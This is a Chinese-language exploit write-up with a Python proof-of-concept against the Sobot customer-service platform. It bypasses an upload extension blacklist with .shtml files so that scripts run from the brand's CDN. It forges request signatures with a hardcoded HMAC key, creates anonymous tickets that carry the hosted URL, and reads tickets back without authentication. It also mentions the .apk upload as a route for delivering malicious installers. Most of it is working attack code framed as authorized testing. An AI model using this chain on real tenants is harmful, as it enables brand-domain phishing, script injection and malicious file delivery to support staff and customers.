# Sobot 智齿客服 .shtml 上传绕过 → 品牌 CDN 活动内容托管 + 匿名工单投递

> 授权测试复现脚本。全程只用自控邮箱、自控 uid 与自建标记对象；不读取任何非自控工单/附件，不登录坐席账号。

## 0. 链路一图

```
POST /ws-service/fileUploadForPostMsgBypc/v2   (pid=SYS, file=x.shtml, 零凭据)
        │  200 {"fileName":"x.shtml","url":"https://img-sg.sobot.io/<SYS>/.../xxx.shtml"}
        ▼
GET  https://img-sg.sobot.io/.../xxx.shtml
        │  200 content-type: text/html
        │  content-security-policy / x-content-type-options / content-disposition 全缺
        ▼
headless Chromium → 内联 <script> 在该品牌域下真实执行（DOM 被改写）
        │
        ▼  （可选，证明"投递面"）
POST /chat-visit/user/init/v7            → uid + deployId（无签名）
POST /chat-web/data/postMsgV2.action     → visitorSign 自签，fileStr 挂上述 URL，匿名建单
GET  /ws-service/getUserDealTicketInfoListForV7 → 完全匿名回吐 fileList（可下载 URL）
```

## 1. 前置条件

| 项 | 说明 |
|---|---|
| 租户 sysNum | 目标站点 HTML/客服 JS 中公开，通常 `pid == Bno == sysNum == companyId` |
| 鉴权 | **无**（上传、init/v7、建单、读回均可匿名；visitorSign 只是防篡改签名，密钥公开） |
| hmacKey | `sobot*&^%$#@!` —— 硬编码在 Sobot 访客端 JS，属公开常量，非私密凭据 |
| 网络 | img-sg.sobot.io 部分网络要求 HTTP/2；sg.sobot.com 有串行延迟限制（实测单请求 ≥6s） |

## 2. 黑名单（租户下发的 `legalFileTypeList`，审计时字段名按实际核对）

- 覆盖（被拒）：`html htm HTML xhtml xml svg js php exe` 等 24 项
- **未覆盖（可用）**：`shtml`、`shtm`、`apk`、`zip`、`pdf`、`txt`
- 被拒回显统一为 `{"status":2}`
- 只校验扩展名字符串，不校验文件魔数（`x.shtml` 内容标为 `image/png` 也照收）

## 3. 复现脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Sobot .shtml 绕过上传 -> CDN 活动内容 -> 匿名工单投递
用法: python3 poc.py            # 全链路（上传/校验/建单/读回）
      python3 poc.py upload     # 只做上传 + 交付头校验
仅对授权目标使用。
"""
import hashlib
import hmac
import json
import sys
import time

import requests

# ---- 目标参数：换成目标站点客服 JS 里的 sysNum ----
SYS   = "a7fa97786c614c0d9acb34afd243f1dc"   # = pid = Bno = companyId（示例租户）
BNO   = SYS
CHAT  = "https://sg.sobot.com"
IMG   = "https://img-sg.sobot.io"

# 公开常量：硬编码于 Sobot 访客端 JS，不是私密密钥
HMAC_KEY = b"sobot*&^%$#@!"

MARK  = "mktest%d" % int(time.time())
EMAIL = "attacker@example.com"     # 自控邮箱，仅用于自建对象

s = requests.Session()
s.headers.update({"User-Agent": "Mozilla/5.0 (X11; Linux x86_64)"})


def sha256(b):
    return hashlib.sha256(b).hexdigest()


def visitor_sign(path, params, ts):
    """Sobot visitorSign = HMAC-SHA256(hmacKey, path + 参数值按 key 字典序拼接 + timestamp)

    注意：不同前端版本对"timestamp 是否参与字典序拼接"、path 是否带 query 有差异。
    签名对不上（返回签名错误/999999）时，用 devtools 抓一条真实前端请求逐项比对。
    """
    concat = "".join(str(params[k]) for k in sorted(params) if k != "timestamp")
    msg = "%s%s%s" % (path, concat, ts)
    return hmac.new(HMAC_KEY, msg.encode(), hashlib.sha256).hexdigest()


def signed(path, params):
    p = dict(params)
    ts = int(time.time() * 1000)
    p["timestamp"] = ts
    p["visitorSign"] = visitor_sign(path, p, ts)
    return p


# ---------- 3.1 零凭据上传 ----------
def upload(name, body, ctype="image/png", uid=None):
    data = {"pid": SYS}
    headers = {}
    if uid:  # 加上 uid/type/Bno 也可，非必需
        data.update({"uid": uid, "type": "ticket"})
        headers = {"Bno": BNO, "sysnum": SYS, "uid": uid, "language": "en-US"}
    r = s.post("%s/ws-service/fileUploadForPostMsgBypc/v2" % CHAT,
               data=data,
               files={"file": (name, body, ctype)},
               headers=headers, timeout=120)
    try:
        j = r.json()
    except Exception:
        j = {"_raw": r.text[:300]}
    print("[upload] %s -> %s %s" % (name, r.status_code, json.dumps(j, ensure_ascii=False)))
    return j.get("url")


# ---------- 3.2 交付头校验 ----------
def check_delivery(url):
    try:
        r = s.get(url, timeout=120)           # 失败时: curl --http2 -D - <url>
    except Exception as e:
        print("[cdn] GET 失败，改用 HTTP/2: curl --http2 -D - '%s'  (%s)" % (url, e))
        return None
    h = r.headers
    out = {
        "status": r.status_code,
        "content_type": h.get("content-type"),
        "csp": h.get("content-security-policy"),
        "xcto": h.get("x-content-type-options"),
        "cd": h.get("content-disposition"),
        "server": h.get("server"),
        "via": h.get("via"),
        "body_sha256": sha256(r.content),
    }
    print("[cdn] %s" % json.dumps(out, ensure_ascii=False))
    ok = (r.status_code == 200
          and (h.get("content-type") or "").lower().startswith("text/html")
          and not h.get("content-security-policy")
          and not h.get("x-content-type-options")
          and not h.get("content-disposition"))
    print("[cdn] 活动内容判定:", "PASS" if ok else "FAIL")
    return r.content if ok else None


# ---------- 3.3 匿名访客身份 ----------
def init_uid():
    r = s.post("%s/chat-visit/user/init/v7" % CHAT,
               data={"sysNum": SYS, "email": EMAIL, "customerEmail": EMAIL},
               timeout=120)
    j = r.json()
    print("[init/v7]", json.dumps(j, ensure_ascii=False)[:400])
    d = j.get("data") or j
    return d.get("uid"), d.get("deployId")


def derive_uid():
    """备用：uid 常可由 MD5(sysNum + 邮箱) 推导"""
    return hashlib.md5((SYS + EMAIL).encode()).hexdigest()


# ---------- 3.4 匿名建单（挂 CDN URL） ----------
def submit_ticket(uid, deploy_id, file_urls):
    path = "/chat-web/data/postMsgV2.action"
    form = {
        "companyId": SYS,
        "uid": uid,
        "partnerId": EMAIL,
        "sysNum": SYS,
        "ticketFlag": "1",
        "customerId": hashlib.md5(EMAIL.encode()).hexdigest(),
        "source": "4",           # 字段名以实际前端为准
        "customerSource": "4",
        "ticketFrom": "21",
        "deployId": deploy_id,
        "templateId": "1",
        "ticketTypeId": "9",
        "ticketTitle": "[SECURITY TEST %s]" % MARK,
        "ticketContent": "authorized security test; self-owned objects only",
        "customerEmail": EMAIL,
        "extendFields": "[]",
        "fileStr": ";".join(file_urls),
        "authorizeAgree": "1",
    }
    r = s.post(CHAT + path, data=signed(path, form), timeout=120)
    print("[submit] %s %s" % (r.status_code, r.text[:400]))
    try:
        return r.json().get("data", {}).get("ticketId") or r.json().get("ticketId")
    except Exception:
        return None


# ---------- 3.5 完全匿名读回 ----------
def read_back(deploy_id, ticket_id, uid=None):
    path = "/ws-service/getUserDealTicketInfoListForV7"
    params = {"deployId": deploy_id, "ticketId": ticket_id, "companyId": SYS}
    # 材料实测：即使不带 uid/partnerId/Cookie，仅带自签 visitorSign 即可读
    r = s.get(CHAT + path, params=signed(path, params), timeout=120)
    print("[read] %s %s" % (r.status_code, r.text[:800]))
    try:
        return r.json().get("data", {}).get("fileList")
    except Exception:
        return None


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "full"

    payload = (
        '<html><body><b id="%s">%s</b>'
        '<script>document.title="%s";'
        'var d=document.createElement("div");d.id="exec_%s";'
        'document.body.appendChild(d);</script></body></html>'
        % (MARK, MARK, MARK, MARK)
    ).encode()

    # 3.1 主对象：.shtml
    url = upload(MARK + ".shtml", payload, "image/png")
    if not url:
        print("[!] 上传失败：检查 pid 是否为该租户 sysNum、是否与 Bno 一致")
        return
    check_delivery(url)

    # 3.1b 对照：.shtm（同载荷，预期 text/plain 且不执行）
    url_ctrl = upload(MARK + ".shtm", payload, "image/png")
    if url_ctrl:
        check_delivery(url_ctrl)

    # 3.1c 对照：.apk（支撑恶意安装包投递面）
    apk = b"PK\x03\x04" + b"\x00" * 64
    url_apk = upload(MARK + ".apk", apk, "application/vnd.android.package-archive")
    if url_apk:
        check_delivery(url_apk)

    # 3.1d 被拦对照：.html（预期 {"status":2}）
    upload(MARK + ".html", payload, "text/html")

    if mode != "full":
        return

    uid, deploy_id = init_uid()
    uid = uid or derive_uid()
    print("[*] uid=%s deployId=%s" % (uid, deploy_id))

    files = [u for u in (url, url_ctrl) if u]
    ticket_id = submit_ticket(uid, deploy_id, files)
    print("[*] ticketId=%s" % ticket_id)
    if ticket_id:
        read_back(deploy_id, ticket_id)


if __name__ == "__main__":
    main()
```

## 4. 判据 / 证伪

成立需同时满足：

1. 上传返回 200 且带可用 `img-sg.sobot.io` URL（`{"status":2}` 即失败）；
2. 该 URL `content-type: text/html`，且 **无** CSP / X-Content-Type-Options / Content-Disposition；
3. 响应体 sha256 与上传字节一致（未被改写）；
4. headless Chromium 打开后 `document.contentType=text/html`、`document.title` 被脚本改写、注入节点出现；
5. `.shtm` 同载荷对照为 `text/plain` 且 script 不执行 —— 证明执行取决于扩展名映射的 Content-Type。

证伪条件：若 .shtml URL 出现 CSP 或 `X-Content-Type-Options: nosniff`、或以 `text/plain`/`attachment` 交付、headless 不执行脚本，则本条不成立（说明该 CDN/租户配置已收紧）。

## 5. 失败原因速查

| 现象 | 原因 |
|---|---|
| `{"status":2}` | pid 无效 / 与 Bno 不一致；或扩展名在黑名单（html/htm/HTML/xhtml/svg/js/exe/php/xml） |
| `403 AccessDenied` | 对象键不存在（CDN 只对真实写入的键可达），用返回的 url 原样访问 |
| `{"retCode":"999999"}` | ticketId/deployId 不存在或不属于该租户 |
| 建单签名错 | visitorSign 的拼接顺序、timestamp 是否参与、path 是否含 query 与目标版本不一致；抓真实前端请求比对 |
| 下载卡住/403 | img-sg.sobot.io 需 HTTP/2，用 `curl --http2 -D -`；sg.sobot.com 有串行限速，勿并发猛打 |

## 6. 红线

仅使用自控邮箱、自控 uid 与自建标记对象；不读取任何非自控工单/附件；不登录或尝试坐席账号；零外链、零外发。